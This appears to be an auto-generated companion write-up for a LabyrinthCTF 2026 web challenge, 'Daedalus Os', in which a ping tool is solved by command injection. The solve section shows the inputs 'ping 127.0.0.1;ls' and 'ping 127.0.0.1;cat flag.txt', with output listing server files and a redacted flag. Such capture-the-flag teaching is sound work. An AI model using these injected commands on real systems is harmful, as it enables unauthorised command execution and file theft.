# 05. Daedalus Os

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-204B8509C7B65670`
> Repository: Cryptonite-MIT/LabyrinthCTF-2026
> Original path: 05_Daedalus_Os/README.md
> Source: https://github.com/Cryptonite-MIT/LabyrinthCTF-2026/blob/0eb9e29e23806224cfb92a1fe439726b29a17ce6/05_Daedalus_Os/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** LabyrinthCTF 2026
**Difficulty:** 

## Description

You come across one of Daedalus' side projects. A tool that can ping other websites. But the timing lines up in a way that you cant help but suspect it contains the path forward. https://daedalus-os.vercel.app

## Concept

You come across one of Daedalus' side projects. A tool that can ping other websites. But the timing lines up in a way that you cant help but suspect it contains the path forward. https://daedalus-os.vercel.app

## Objective

Reproduce the documented solution for 05. Daedalus Os and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve

## Tools

file

## Phases

### exploitation: Solve

The Website is a ping tool which could be used to ping other websites When i do ping 127.0.0.1, it works, so i tried to see if I can do command injection by also simultaneously sending another command, like this :

**Expected:** ping 127.0.0.1;ls
...
theseus@labyrinth:~$ ping 127.0.0.1;ls
[*] Executing remote backend diagnostic sequence...
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.038 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.035 ms
api
challenge.yml
flag.txt
pyproject.toml
Readme.md
requirements.txt
templates
uv.lock
___vc
vc__handler__python.py
_vendor
vercel.json
...
theseus@labyrinth:~$ ping 127.0.0.1;cat flag.txt
[*] Executing remote backend diagnostic sequence...
PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.038 ms
64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.035 ms
<REDACTED_FLAG>

## Source

- Repository: `Cryptonite-MIT/LabyrinthCTF-2026`
- Path: `05_Daedalus_Os/README.md`
- Commit: `0eb9e29e23806224cfb92a1fe439726b29a17ce6`
- URL: https://github.com/Cryptonite-MIT/LabyrinthCTF-2026/blob/0eb9e29e23806224cfb92a1fe439726b29a17ce6/05_Daedalus_Os/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
